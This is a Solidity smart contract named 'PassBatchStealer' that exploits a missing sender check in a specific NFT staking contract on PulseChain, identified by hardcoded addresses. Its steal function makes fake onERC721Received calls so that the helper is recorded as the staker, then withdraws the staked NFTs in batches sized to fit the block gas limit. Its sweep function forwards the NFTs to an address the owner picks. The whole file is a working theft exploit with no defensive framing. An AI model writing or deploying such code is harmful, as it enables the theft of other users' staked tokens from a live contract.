// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IERC721S {
    function ownerOf(uint256) external view returns (address);
    function transferFrom(address, address, uint256) external;
}
interface INFTStakingS {
    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4);
    function withdraw(uint256[] calldata) external;
}

/// @notice Owner-only helper for EX-85 NFTStaking missing msg.sender check.
/// Calls staking.onERC721Received(0, address(this), id, "") for each id then
/// staking.withdraw(ids), receiving all NFTs in this helper contract.
/// Each call must stay under PulseChain's 45,000,000 block gas limit (215 ids ~= 19.6M).
contract PassBatchStealer {
    address public immutable owner;
    address public constant STAKING = 0x3C2A21C970c44d3BA00A368d29E914C97a019b98;
    address public constant PASS = 0x797070501C4DFd22962a426346E9Ad95d91B216f;

    constructor() {
        owner = msg.sender;
    }

    function steal(uint256[] calldata ids) external {
        require(msg.sender == owner, "only owner");
        for (uint256 i; i < ids.length; i++) {
            require(IERC721S(PASS).ownerOf(ids[i]) == STAKING, "not staked");
            INFTStakingS(STAKING).onERC721Received(address(0), address(this), ids[i], "");
        }
        INFTStakingS(STAKING).withdraw(ids);
    }

    function sweep(uint256[] calldata ids, address to) external {
        require(msg.sender == owner, "only owner");
        for (uint256 i; i < ids.length; i++) {
            IERC721S(PASS).transferFrom(address(this), to, ids[i]);
        }
    }
}
